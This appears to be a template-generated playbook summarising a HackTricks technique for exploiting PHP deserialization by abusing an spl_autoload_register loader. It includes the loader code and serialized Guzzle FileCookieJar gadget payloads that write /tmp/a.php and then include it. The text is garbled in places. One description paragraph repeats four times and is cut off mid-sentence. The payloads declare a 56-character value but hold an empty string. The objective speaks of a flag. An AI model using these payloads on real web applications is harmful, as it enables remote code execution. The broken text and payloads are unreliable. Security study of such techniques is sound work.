# PHP - Deserialization + Autoload Classes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D52ED3E0D0073864`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/php-deserialization-+-autoload-classes.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/php-deserialization-+-autoload-classes.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

We are in a situation where we found a PHP deserialization in a webapp with no library vulnerable to gadgets inside phpggc. However, in the same container there was a different composer webapp with vulnerable libraries. Therefore, the goal was to load the composer loader of the other webapp and abuse it to load a gadget that will exploit that library with a gadget from the webapp vulnerable to deserialization. Steps: You have found a deserialization and there isn’t any gadget in the current app code You can abuse a spl_autoload_register function like the following to load any local file with .php extension For that you use a deserialization where the name of the class is going to be inside $

## Concept

We are in a situation where we found a PHP deserialization in a webapp with no library vulnerable to gadgets inside phpggc. However, in the same container there was a different composer webapp with vulnerable libraries. Therefore, the goal was to load the composer loader of the other webapp and abuse it to load a gadget that will exploit that library with a gadget from the webapp vulnerable to deserialization. Steps: You have found a deserialization and there isn’t any gadget in the current app code You can abuse a spl_autoload_register function like the following to load any local file with .php extension For that you use a deserialization where the name of the class is going to be inside $

## Objective

Reproduce the documented solution for PHP - Deserialization + Autoload Classes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP deserialization + spl\_autoload\_register + LFI/Gadget
- PHP deserialization + spl\_autoload\_register + LFI/Gadget (command 2)
- PHP deserialization + spl\_autoload\_register + LFI/Gadget (command 3)

## Tools

file

## Phases

### analysis: PHP deserialization + spl\_autoload\_register + LFI/Gadget

We are in a situation where we found a PHP deserialization in a webapp with no library vulnerable to gadgets inside phpggc. However, in the same container there was a different composer webapp with vulnerable libraries. Therefore, the goal was to load the composer loader of the other webapp and abuse it to load a gadget that will exploit that library with a gadget from the webapp vulnerable to deserialization. Steps: You have found a deserialization and there isn’t any gadget in the current app

```php
spl_autoload_register(function ($name) {

   if (preg_match('/Controller$/', $name)) {
       $name = "controllers/${name}";
   } elseif (preg_match('/Model$/', $name)) {
       $name = "models/${name}";
   } elseif (preg_match('/_/', $name)) {
       $name = preg_replace('/_/', '/', $name);
   }

   $filename = "/${name}.php";

   if (file_exists($filename)) {
       require $filename;
   }
   elseif (file_exists(__DIR__ . $filename)) {
       require __DIR__ . $filename;
   }
});
```

### analysis: PHP deserialization + spl\_autoload\_register + LFI/Gadget (command 2)

We are in a situation where we found a PHP deserialization in a webapp with no library vulnerable to gadgets inside phpggc. However, in the same container there was a different composer webapp with vulnerable libraries. Therefore, the goal was to load the composer loader of the other webapp and abuse it to load a gadget that will exploit that library with a gadget from the webapp vulnerable to deserialization. Steps: You have found a deserialization and there isn’t any gadget in the current app

```php
a:2:{s:5:"Extra";O:28:"www_frontend_vendor_autoload":0:{}s:6:"Extra2";O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{s:7:"cookies";a:1:{i:0;O:27:"GuzzleHttp\Cookie\SetCookie":1:{s:4:"data";a:3:{s:7:"Expires";i:1;s:7:"Discard";b:0;s:5:"Value";s:56:"";}}}s:10:"strictMode";N;s:8:"filename";s:10:"/tmp/a.php";s:19:"storeSessionCookies";b:1;}}
```

### analysis: PHP deserialization + spl\_autoload\_register + LFI/Gadget (command 3)

We are in a situation where we found a PHP deserialization in a webapp with no library vulnerable to gadgets inside phpggc. However, in the same container there was a different composer webapp with vulnerable libraries. Therefore, the goal was to load the composer loader of the other webapp and abuse it to load a gadget that will exploit that library with a gadget from the webapp vulnerable to deserialization. Steps: You have found a deserialization and there isn’t any gadget in the current app

```php
a:3:{s:5:"Extra";O:28:"www_frontend_vendor_autoload":0:{}s:6:"Extra2";O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{s:7:"cookies";a:1:{i:0;O:27:"GuzzleHttp\Cookie\SetCookie":1:{s:4:"data";a:3:{s:7:"Expires";i:1;s:7:"Discard";b:0;s:5:"Value";s:56:"";}}}s:10:"strictMode";N;s:8:"filename";s:10:"/tmp/a.php";s:19:"storeSessionCookies";b:1;}s:6:"Extra3";O:5:"tmp_a":0:{}}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/php-deserialization-+-autoload-classes.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/php-deserialization-+-autoload-classes.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
